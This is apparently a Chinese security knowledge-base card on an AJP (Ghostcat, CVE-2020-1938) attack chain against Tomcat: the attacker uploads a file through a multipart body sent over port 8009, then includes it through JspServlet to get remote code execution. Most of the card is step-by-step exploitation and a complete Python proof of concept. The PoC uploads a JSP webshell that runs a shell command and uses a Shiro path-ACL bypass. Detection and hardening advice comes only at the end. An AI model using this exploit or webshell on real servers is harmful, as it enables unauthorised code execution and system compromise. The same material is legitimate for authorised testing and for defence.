---
id: web-java-component-tomcat-ajp-multipart-body-upload-include-rce
title: 经 AJP 8009 直接发送 multipart 请求体上传文件，再用 javax.servlet.include.path_info 让 JspServlet 编译执行
type: scenario
domain: web
path: web/java/component/tomcat
technique: tomcat-ajp-body-multipart-upload-then-include-jsp-rce
tags:
- java
- tomcat
- ajp
- upload
- file-inclusion
- jsp
- rce
- ghostcat
cve:
- CVE-2020-1938
severity: critical
confidence: medium
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1004
  verified_at: '2026-11-22T03:41:31+08:00'
  notes: 已对照原文核对：AjpBodyRequest 按 SC_REQ_CONTENT_LENGTH 发送 multipart body、SC_REQ_CONTENT_TYPE 指定边界、include request_uri=/;/admin/upload 与 path_info=/、servlet_path=空、第二请求用 include.path_info 指向落盘文件名经 JspServlet 编译，均与原文代码一致；与既有 CVE-2020-1938 卡（需目标已有可控文件）差异成立；cve 字段沿用 Ghostcat include 原语关联。
url: /docs/web/java/component/tomcat/web-java-component-tomcat-ajp-multipart-body-upload-include-rce/
draft: false
kb_aliases:
- AJP 上传文件
- AJP multipart upload
- AjpBodyRequest 上传
- AJP 未授权上传 getshell
- Ghostcat 上传变体
- ajpy 文件上传
---

## 一句话结论

AJP 协议不仅能发请求头/属性，还能在 forward request 之后单独发送请求体（`AjpBodyRequest`）：攻击者可用 `SC_REQ_CONTENT_TYPE`、`SC_REQ_CONTENT_LENGTH` 加一段 multipart body，把含 JSP 代码的「图片」直接 POST 到 Tomcat 的任意上传接口（必要时配合 `javax.servlet.include.*` 属性访问受保护上传路径），完全绕过前置 Web 服务器的鉴权与 WAF；拿到落盘文件名后，再用 Ghostcat 同款 `javax.servlet.include.path_info` 让 JspServlet 把该文件当 JSP 编译执行，从而在「目标上没有现成可控文件」时也能打通 AJP → 上传 → 包含 RCE 的完整链。

## 原理

- **AJP 请求体机制**：AJP13 的 forward request（`AjpForwardRequest`）只携带 method、req_uri、headers、attributes；请求 body 由后续的 `AjpBodyRequest` 数据包按 `SC_REQ_CONTENT_LENGTH` 发送，Tomcat 端像普通 HTTP 请求一样从输入流读取。因此只要正确填写 `Content-Type: multipart/form-data; boundary=...` 与长度，就能把任意 multipart 表单塞进 AJP 请求。
- **为什么能绕过前置防护**：AJP Connector 默认信任来自前置 Apache/httpd 的连接，Tomcat 不会对属性来源做二次校验。攻击者直连 8009 时，请求不经过前端的认证、WAF、URL 规范化，上传接口收到的就是一个「合法」的 POST；同时可以用 `javax.servlet.include.request_uri/path_info/servlet_path` 让 Tomcat 把请求路由到指定的受保护 servlet（例如 `/;/admin/upload` 这类对 Shiro 放行、对 Spring 命中管理路由的形态）。
- **上传部分**：multipart 表单只需一个文件字段（如 `name="file"; filename="shell.jpg"`）和 JSP 内容（`<% ...Runtime.getRuntime().exec(...)... %>`）。Tomcat 的上传接口通常会返回保存后的文件名/路径；`AjpResponse` 的数据包可直接读回该响应。该构造与 AJPy `tomcat.py` 用 AJP 调用 `/manager/html/upload` 部署 WAR 的方式同源——那里同样是把文件内容作为 body 经 `AjpBodyRequest` 发送。
- **包含执行部分**：Tomcat 的 `DefaultServlet`/`JspServlet` 会优先采用 `javax.servlet.include.servlet_path` 与 `javax.servlet.include.path_info`。把 `include.servlet_path` 设为 `/`、`include.path_info` 指向已上传文件，再请求一个映射到 JspServlet 的 URI（如 `/uploads/1.jsp`），Jasper 会把目标文件当作 JSP 源码编译，扩展名不是 `.jsp` 也照样执行。这与 CVE-2020-1938（Ghostcat）的包含原语相同，区别是本卡不需要目标上事先存在可控内容。
- **为什么需要 AJP 而不是普通 HTTP**：普通 HTTP 场景下上传接口要么有前端/框架鉴权，要么有 WAF 拦截 multipart 里的 JSP 特征；AJP 直连同时绕开两者，并且能精确控制 include 属性，使「上传到哪、包含哪个文件」都可控。

## 触发条件

- Tomcat AJP Connector（默认 8009）对攻击者可达，且未配置/使用强 `secret` 校验。
- 目标存在接受 multipart 文件的上传接口（普通业务上传或 `/manager/html/upload`，后者需 Manager 凭据），且上传目录可被 Web 访问或可经 include 编译。
- Tomcat 仍受 CVE-2020-1938 类 include 属性问题影响（`javax.servlet.include.*` 可由 AJP 客户端注入），JspServlet 默认启用。
- 上传响应能返回文件名/路径，或保存路径可预测（固定目录、时间戳命名等）。

## 利用步骤

1. 用 AJP 客户端连接 8009，确认可发 forward request（known secret 或默认信任）。
2. 本地构造 multipart body：`Content-Disposition: form-data; name="file"; filename="shell.jpg"`，内容为 JSP 代码；记录精确字节长度。
3. 发送 forward request：method=`POST`，URI 设为上传接口或可路由到它的路径；headers 至少包含
   `SC_REQ_CONTENT_TYPE: multipart/form-data; boundary=----WebKitFormBoundary...` 与
   `SC_REQ_CONTENT_LENGTH: <长度>`；如需绕过 Shiro 等路径 ACL，同时带属性
   `javax.servlet.include.request_uri=/;/admin/upload`、`javax.servlet.include.path_info=/`、`javax.servlet.include.servlet_path=""`。
4. 紧跟一个 `AjpBodyRequest` 发送 body，读取 `AjpResponse`；响应里通常能拿到上传后的文件名（如 `xxx.jpg`）。
5. 再建一个 AJP 请求，属性设为 `javax.servlet.include.request_uri=/`、`javax.servlet.include.path_info=<上传文件名>`、`javax.servlet.include.servlet_path=/`，URI 用 `/uploads/1.jsp` 之类能进入 JspServlet 的路径，触发编译执行。
6. 读取响应中的命令输出；清理上传文件，避免留存。

## PoC

```python
import os
from ajpy.ajp import AjpResponse, AjpForwardRequest, AjpBodyRequest
from tomcat import Tomcat

gc = Tomcat("127.0.0.1", 8009)
filename = "shell.jpg"
payload = ('<% out.println(new java.io.BufferedReader(new java.io.InputStreamReader('
           'Runtime.getRuntime().exec("cat /flag.txt").getInputStream())).readLine()); %>')
with open("/tmp/request", "w+b") as f:
    f.write(('------WebKitFormBoundaryb2qpuwMoVtQJENti\r\n'
             'Content-Disposition: form-data; name="file"; filename="%s"\r\n'
             'Content-Type: application/octet-stream\r\n\r\n' % filename).encode())
    f.write(payload.encode())
    f.write(b"\r\n------WebKitFormBoundaryb2qpuwMoVtQJENti--\r\n")

data_len = os.path.getsize("/tmp/request")
headers = {
    "SC_REQ_CONTENT_TYPE": "multipart/form-data; boundary=----WebKitFormBoundaryb2qpuwMoVtQJENti",
    "SC_REQ_CONTENT_LENGTH": "%d" % data_len,
}
attributes = [
    {"name": "req_attribute", "value": ("javax.servlet.include.request_uri", "/;/admin/upload")},
    {"name": "req_attribute", "value": ("javax.servlet.include.path_info", "/")},
    {"name": "req_attribute", "value": ("javax.servlet.include.servlet_path", "")},
]
hdrs, data = gc.perform_request("/", headers=headers, method="POST", attributes=attributes)

with open("/tmp/request", "rb") as f:
    br = AjpBodyRequest(f, data_len, AjpBodyRequest.SERVER_TO_CONTAINER)
    br.send_and_receive(gc.socket, gc.stream)
r = AjpResponse(); r.parse(gc.stream)
shell_path = r.data.decode("utf-8").strip("\x00").split("/")[-1]

gc = Tomcat("127.0.0.1", 8009)
attributes = [
    {"name": "req_attribute", "value": ("javax.servlet.include.request_uri", "/")},
    {"name": "req_attribute", "value": ("javax.servlet.include.path_info", shell_path)},
    {"name": "req_attribute", "value": ("javax.servlet.include.servlet_path", "/")},
]
hdrs, data = gc.perform_request("/uploads/1.jsp", attributes=attributes)
for d in data:
    print(d.data.decode("utf-8", "replace"))
```

说明：上述代码沿用 AJPy 部署 WAR 时「forward + body」的调用形态，并按题目上传接口改写；该思路在挑战设计中作为预期解路径给出，未见完整运行结果公开，故 confidence 标 medium。仅限授权环境。

## 变体与关联

- 前置文件已可控的经典 Ghostcat：[[web-java-component-tomcat-cve-2020-1938-ajp-include-attribute-jsp-rce]]——同一条包含原语，但要求攻击者先通过其他上传/日志/临时文件在目标上留下内容；本卡用 AJP 自身解决「文件从哪来」。
- 上传目标可直接换成 Manager：`/manager/html/upload` 部署 WAR（需凭据），或结合弱口令 Manager 卡。
- 与本篇拆出的 Shiro AJP 绕过卡组合：先用 `include.request_uri=/;/admin/upload` 绕过 Shiro 访问管理员上传，再上传+包含，构成「AJP 未授权 → ACL 绕过 → 上传 → RCE」。
- 若 8009 不可直连，可经 SSRF 或内网横向到达；Tomcat 新版本默认关闭 AJP，需目标显式开启。

## 检测与防御

- **修复**：升级 Tomcat 修复 AJP include 属性问题；不需要 AJP 时移除 Connector，必须使用时绑定 127.0.0.1、配置 `secret` 并设置 `requiredSecret`。
- **上传安全**：上传目录禁止脚本解析（Tomcat 侧不要将其映射到 JspServlet）；文件名随机化、校验 Content-Type 与文件头；上传后重命名并存放于 Web 根之外。
- **检测**：8009 出现非前置代理来源的客户端；AJP 请求携带 `javax.servlet.include.*` 属性；同一连接先发 forward 再发 `AjpBodyRequest` 且 Content-Type 为 multipart；上传目录出现 JSP 特征内容的非脚本文件；Jasper work 目录出现异常编译产物。
- **加固**：在 Tomcat 前统一鉴权与 WAF，不把 AJP 暴露给不可信网络；对上传接口做服务端鉴权而不是仅靠前端路径规则；最小权限运行，限制命令执行与出网。
